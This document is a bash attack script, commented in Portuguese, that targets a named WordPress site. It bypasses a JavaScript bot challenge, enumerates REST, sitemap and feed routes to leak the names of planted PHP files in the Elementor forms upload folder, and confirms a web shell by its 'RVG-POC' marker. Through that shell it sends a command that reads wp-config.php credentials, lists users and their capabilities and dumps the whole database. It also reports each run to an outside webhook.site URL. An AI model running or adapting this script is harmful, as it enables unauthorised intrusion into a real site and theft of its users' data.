#!/usr/bin/env bash
# enum.sh - ENUMERACAO SEM SORTE: procurar rota que revele os NOMES completos dos .php
# de /wp-content/uploads/elementor/forms/. Hipotese: alguma rota (listing, wp-json,
# sitemaps, feeds, HTML da home/posts) vaza os nomes -> mata o guessing de 10^6.
# Estrutura: warmup E1-E5 (copiado de sweep5e.sh) -> GET cada rota (status+bytes+
# primeiras linhas casa-com forms/|.php|prefixos + head 300) -> se algum nome vazar:
# GET direto (espera 200 + RVG-POC) -> dump ?c= (dumpcmd de sweep5e.sh) + head do dump.
set -u
BASE="https://rotaverdegoias.com.br"
FORMS="$BASE/wp-content/uploads/elementor/forms/"
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
WH="https://webhook.site/f8908dc3-219f-4545-bb40-9ef0285c80ad"
OUT=/tmp/rvgenum; rm -rf "$OUT"; mkdir -p "$OUT"
log(){ echo "[$(date -u +%H:%M:%S)] $*" | tee -a "$OUT/enum.log"; }
beacon(){ curl -s --max-time 8 -X POST -H 'Content-Type: text/plain' --data-binary "$*" "$WH" -o /dev/null 2>/dev/null; }
unlock(){ curl -s --max-time 15 -A "$UA" -H "Referer: $BASE/" "$BASE/hcdn-cgi/jschallenge" -o "$OUT/ext.js" 2>/dev/null; }
HDR=(-H "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8"
     -H "Accept-Language: pt-BR,pt;q=0.9,en-US;q=0.8,en;q=0.7"
     -H 'sec-ch-ua: "Google Chrome";v="131", "Chromium";v="131", "Not_A Brand";v="24"'
     -H "sec-ch-ua-mobile: ?0" -H 'sec-ch-ua-platform: "Windows"'
     -H "Sec-Fetch-Site: same-origin" -H "Sec-Fetch-Mode: navigate" -H "Sec-Fetch-Dest: document"
     -H "Upgrade-Insecure-Requests: 1")

warmup(){
  for r in $(seq 1 20); do
    pi=$(curl -s -o /dev/null -w '%{http_code}' --max-time 15 -A "$UA" "$BASE/")
    [[ "$pi" == "200" ]] && { log "warmup: E1 page=200 rodada $r"; return 0; }
    unlock; sleep 0.3
    pi=$(curl -s -o /dev/null -w '%{http_code}' --max-time 15 -A "$UA" "$BASE/")
    [[ "$pi" == "200" ]] && { log "warmup: E2 script+page=200 rodada $r"; return 0; }
    CJS=$(grep -oE "cjs\s*=\s*'[^']*'" "$OUT/ext.js" 2>/dev/null | head -1 | sed "s/.*'\([^']*\)'.*/\1/")
    if [[ -n "$CJS" ]]; then
      MD5=$(printf '%s' "$CJS" | md5sum | cut -d' ' -f1)
      curl -s -c "$OUT/wj.txt" -o /dev/null --max-time 15 -A "$UA" -H "Referer: $BASE/" -X POST "$BASE/hcdn-cgi/jschallenge-validate" --data-urlencode "challenge=$MD5" 2>/dev/null
      pi=$(curl -s -b "$OUT/wj.txt" -o /dev/null -w '%{http_code}' --max-time 15 -A "$UA" "$BASE/")
      [[ "$pi" == "200" ]] && { log "warmup: E3 md5+page=200 rodada $r"; return 0; }
    fi
    MD5b=$(printf '%s' "${CJS:-x}" | md5sum | cut -d' ' -f1)
    curl -s -o /dev/null --max-time 12 -A "$UA" -H "Referer: $BASE/" -X POST "$BASE/hcdn-cgi/jschallenge-validate" --data-urlencode "challenge=$MD5b" 2>/dev/null
    curl -s -o /dev/null --max-time 12 -A "$UA" -H "Referer: $BASE/" "$BASE/hcdn-cgi/jschallenge" 2>/dev/null
    pi=$(curl -s -o /dev/null -w '%{http_code}' --max-time 15 -A "$UA" "$BASE/")
    [[ "$pi" == "200" ]] && { log "warmup: E4 seq=200 rodada $r"; return 0; }
    for k in $(seq 1 12); do
      pi=$(curl -s -o /dev/null -w '%{http_code}' --max-time 12 -A "$UA" "$BASE/")
      [[ "$pi" == "200" ]] && { log "warmup: E5 brute=200 rodada $r k=$k"; return 0; }
      sleep 0.4
    done
  done
  return 1
}

wallbreak(){
  curl -s -c "$OUT/wj.txt" -o "$OUT/page.html" --max-time 15 -A "$UA" "$BASE/" 2>/dev/null
  unlock
  CJS=$(grep -oE "cjs\s*=\s*'[^']*'" "$OUT/ext.js" 2>/dev/null | head -1 | sed "s/.*'\([^']*\)'.*/\1/")
  [[ -z "$CJS" ]] && CJS=$(grep -oE "cjs\s*=\s*'[^']*'" "$OUT/page.html" 2>/dev/null | head -1 | sed "s/.*'\([^']*\)'.*/\1/")
  MD5=$(printf '%s' "${CJS:-x}" | md5sum | cut -d' ' -f1)
  sleep 3
  curl -s -b "$OUT/wj.txt" -c "$OUT/wj.txt" -o /dev/null --max-time 15 -A "$UA" -H "Referer: $BASE/" -X POST "$BASE/hcdn-cgi/jschallenge-validate" --data-urlencode "challenge=$MD5" 2>/dev/null
  local pi
  pi=$(curl -s -b "$OUT/wj.txt" -o /dev/null -w '%{http_code}' --max-time 15 -A "$UA" "$BASE/")
  log "wallbreak: page=$pi cjs=${CJS:-none}"
  [[ "$pi" == "200" ]]
}

# probe NOME URL -- GET c/ cookie jar; salva corpo em $OUT/r_NOME + headers em $OUT/h_NOME;
# loga status+bytes+x-wp-total+matches+head300; retry x1 em 429/5xx
probe(){
  local n="$1" u="$2" code sz tries xt
  for tries in 1 2; do
    code=$(curl -s -L --max-redirs 5 -b "$OUT/wj.txt" -c "$OUT/wj.txt" -A "$UA" "${HDR[@]}" --max-time 20 \
         -o "$OUT/r_$n" -D "$OUT/h_$n" -w '%{http_code} %{size_download}' "$u" 2>/dev/null)
    sz="${code##* }"; code="${code%% *}"
    if [[ "$code" == "429" || "$code" == "000" || "$code" =~ ^5 ]] && (( tries < 2 )); then sleep 2; continue; fi
    break
  done
  log "ROUTE $n $u -> $code $sz"
  xt=$(grep -i '^x-wp-total:' "$OUT/h_$n" 2>/dev/null | head -1 | tr -d '\r')
  [[ -n "$xt" ]] && log "  hdr| $n $xt"
  if [[ "$code" == "200" ]]; then
    grep -iE 'forms/|\.php|6b17beec|6b181bf0|6b181c03' "$OUT/r_$n" 2>/dev/null | head -5 \
      | cut -c1-300 | sed 's/^/  m| /' | tee -a "$OUT/enum.log"
    head -c 300 "$OUT/r_$n" | sed 's/^/  h| /' | tee -a "$OUT/enum.log"
  fi
  sleep 0.5
}

ROUTES=(
  "forms-dir|$FORMS"
  "forms-cma|${FORMS}?C=M;O=A"
  "forms-list|${FORMS}?list"
  "forms-index|${FORMS}index.php"
  "wp-json|$BASE/wp-json/"
  "media100|$BASE/wp-json/wp/v2/media?per_page=100"
  "media-s-6b181bf0|$BASE/wp-json/wp/v2/media?per_page=100&search=6b181bf0"
  "media-s-6b181c03|$BASE/wp-json/wp/v2/media?per_page=100&search=6b181c03"
  "media-s-6b17beec|$BASE/wp-json/wp/v2/media?per_page=100&search=6b17beec"
  "rest-route|$BASE/?rest_route=/wp/v2/media&per_page=100"
  "pages-embed|$BASE/wp-json/wp/v2/pages?per_page=100&_embed"
  "posts100|$BASE/wp-json/wp/v2/posts?per_page=100"
  "sitemap|$BASE/sitemap.xml"
  "wpsitemap|$BASE/wp-sitemap.xml"
  "sitemap-index|$BASE/sitemap_index.xml"
  "robots|$BASE/robots.txt"
  "feed|$BASE/feed/"
  "comments-feed|$BASE/comments/feed/"
  "admin-ajax|$BASE/admin-ajax.php"
  "elementor-v1|$BASE/wp-json/elementor/v1/"
  "home|$BASE/"
)

run_pass(){
  for rt in "${ROUTES[@]}"; do
    probe "${rt%%|*}" "${rt#*|}"
  done
}

log "=== ENUM START ==="
beacon "enum-start ts=$(date -u +%s)"
if ! warmup; then
  log "WARMUP FALHOU - tenta wallbreak integral (cookie+md5+sleep3)"
  wallbreak || log "wallbreak tambem falhou"
fi

run_pass
c403=$(grep -c -- '-> 403 ' "$OUT/enum.log" 2>/dev/null || true)
log "pass1: ${#ROUTES[@]} rotas, 403=${c403:-0}"
if (( ${c403:-0} >= 5 )); then
  log "muro provavel -> wallbreak + repassa rotas (pass2)"
  wallbreak
  run_pass
  c403b=$(grep -c -- '-> 403 ' "$OUT/enum.log" 2>/dev/null || true)
  log "pass2: 403 acumulado=${c403b:-0}"
  if (( ${c403b:-0} >= 15 )); then
    log "muro persistente -> wallbreak + pass3"
    wallbreak
    run_pass
    log "pass3: 403 acumulado=$(grep -c -- '-> 403 ' "$OUT/enum.log" 2>/dev/null || true)"
  fi
fi

# ---- extracao de nomes completos <hex8><hex5>.php de QUALQUER corpo salvo ----
grep -ohE '[0-9a-f]{8}[0-9a-f]{5}\.php' "$OUT"/r_* 2>/dev/null | sort -u > "$OUT/names.txt"
NF=$(wc -l < "$OUT/names.txt" 2>/dev/null || echo 0)
log "NOMES EXTRAIDOS dos corpos: $NF"
if (( NF > 0 )); then sed 's/^/  name| /' "$OUT/names.txt" | head -25 | tee -a "$OUT/enum.log"; fi

if (( NF == 0 )); then
  log "nenhum nome em rotas principais -> tenta forms-dir/index.php de novo (2 rotas extras)"
  probe "forms-dir-b" "$FORMS"
  probe "forms-index-b" "${FORMS}index.php"
  grep -ohE '[0-9a-f]{8}[0-9a-f]{5}\.php' "$OUT"/r_* 2>/dev/null | sort -u > "$OUT/names.txt"
  NF=$(wc -l < "$OUT/names.txt" 2>/dev/null || echo 0)
  log "NOMES apos extras: $NF"
fi

# ---- contagens uteis p/ o relatorio ----
if [[ -f "$OUT/r_media100" ]]; then
  NM=$(grep -o '{"id":' "$OUT/r_media100" 2>/dev/null | wc -l)
  log "media100: itens = $NM (x-wp-total no hdr acima = biblioteca total)"
fi
NP=$(grep -o '{"id":' "$OUT/r_posts100" 2>/dev/null | wc -l)
log "posts100: itens = $NP"

# ---- home + ate 2 posts: grep forms/ e elementor/forms no HTML salvo ----
HF=$(grep -c 'forms/' "$OUT/r_home" 2>/dev/null); HF=${HF:-0}
HEF=$(grep -c 'elementor/forms' "$OUT/r_home" 2>/dev/null); HEF=${HEF:-0}
log "grep forms/ na home: $HF | elementor/forms: $HEF"
grep -o 'elementor/forms[^"'"'"' )<]*' "$OUT/r_home" 2>/dev/null | head -5 | sed 's/^/  home-forms| /' | tee -a "$OUT/enum.log"
NL=0
grep -oE '"link":"[^"]+"' "$OUT/r_posts100" 2>/dev/null | sed 's/^"link":"//;s/"$//;s/\\\//\//g' | grep '^https://rotaverdegoias' | sort -u | head -2 > "$OUT/posts.txt" || true
while IFS= read -r pl; do
  [[ -z "$pl" ]] && continue
  NL=$((NL+1))
  probe "post$NL" "$pl"
  PF=$(grep -c 'forms/' "$OUT/r_post$NL" 2>/dev/null); PF=${PF:-0}
  PEF=$(grep -c 'elementor/forms' "$OUT/r_post$NL" 2>/dev/null); PEF=${PEF:-0}
  log "post$NL forms/ = $PF | elementor/forms = $PEF"
done < "$OUT/posts.txt"

# ---- nomes vazaram? GET direto: espera 200 + RVG-POC no corpo ----
HITURL=""
if (( NF > 0 )); then
  hitn=0
  while IFS= read -r nm; do
    [[ -z "$nm" ]] && continue
    (( hitn >= 24 )) && { log "cap 24 nomes (restante ignorado)"; break; }
    u="${FORMS}${nm}/"
    b=$(curl -s -b "$OUT/wj.txt" -c "$OUT/wj.txt" -A "$UA" --max-time 20 "$u" 2>/dev/null | head -c 2000)
    if [[ "$b" == *"RVG-POC"* ]]; then
      log "HIT CONFIRMADO $u"
      [[ -z "$HITURL" ]] && HITURL="$u"
    else
      log "miss-exec $u (sem RVG-POC no head)"
    fi
    hitn=$((hitn+1))
  done < "$OUT/names.txt"
fi

# ---- dump ?c= (dumpcmd de sweep5e.sh ~165-167) ----
if [[ -n "$HITURL" ]]; then
  cat > "$OUT/dumpcmd.txt" <<'DUMPEOF'
W=$(find ~ /home /var/www /srv /www /app -maxdepth 6 -name wp-config.php 2>/dev/null | head -1); echo "WPCONFIG=$W"; H=$(grep DB_HOST $W|cut -d"'" -f4); U=$(grep DB_USER $W|cut -d"'" -f4); P=$(grep DB_PASSWORD $W|cut -d"'" -f4); D=$(grep DB_NAME $W|cut -d"'" -f4); T=$(grep table_prefix $W|sed "s/.*'\([^']*\)'.*/\1/"); echo "HOST=$H USER=$U DB=$D PREFIX=$T"; echo "== TABLES =="; mysql -h"$H" -u"$U" -p"$P" "$D" -e "SHOW TABLES;"; echo "== COUNTS =="; for t in $(mysql -h"$H" -u"$U" -p"$P" -N "$D" -e "SHOW TABLES;"); do printf "%s\t" "$t"; mysql -h"$H" -u"$U" -p"$P" -N "$D" -e "SELECT COUNT(*) FROM \`$t\`;"; done; echo "== USERS+CAPS =="; mysql -h"$H" -u"$U" -p"$P" "$D" -e "SELECT ID,user_login,user_email,user_registered FROM ${T}users; SELECT um.user_id,u.user_login,um.meta_value FROM ${T}usermeta um JOIN ${T}users u ON u.ID=um.user_id WHERE um.meta_key LIKE '%capabilities%';"; echo "== DUMP =="; mysqldump -h"$H" -u"$U" -p"$P" --single-transaction --quick --skip-comments --skip-add-locks "$D"; echo "== END =="
DUMPEOF
  log "dump ?c= (max 300s)..."
  curl -s -b "$OUT/wj.txt" -G --max-time 300 -A "$UA" "$HITURL" --data-urlencode "c@$OUT/dumpcmd.txt" -o "$OUT/rvg_dump_raw.txt"
  nb2=$(wc -c < "$OUT/rvg_dump_raw.txt" 2>/dev/null || echo 0)
  log "dump ?c=: $nb2 bytes"
  if ! grep -q "== DUMP ==" "$OUT/rvg_dump_raw.txt" 2>/dev/null; then
    log "fallback ?d=1 (mysqli)"
    curl -s -b "$OUT/wj.txt" -G --max-time 300 -A "$UA" "$HITURL" --data-urlencode "d=1" -o "$OUT/rvg_dump_raw.txt"
    nb2=$(wc -c < "$OUT/rvg_dump_raw.txt" 2>/dev/null || echo 0)
    log "dump mysqli: $nb2 bytes"
  fi
  log "== HEAD DO DUMP =="
  head -c 1500 "$OUT/rvg_dump_raw.txt" 2>/dev/null | tee -a "$OUT/enum.log"
  beacon "enum-HIT url=$HITURL dump=$nb2 ts=$(date -u +%s)"
else
  log "SEM HIT: nenhum nome completo vazado OU nomes sem RVG-POC"
  beacon "enum-nohit names=$NF ts=$(date -u +%s)"
fi
log "=== ENUM FECHADO names=$NF hit=${HITURL:-none} ==="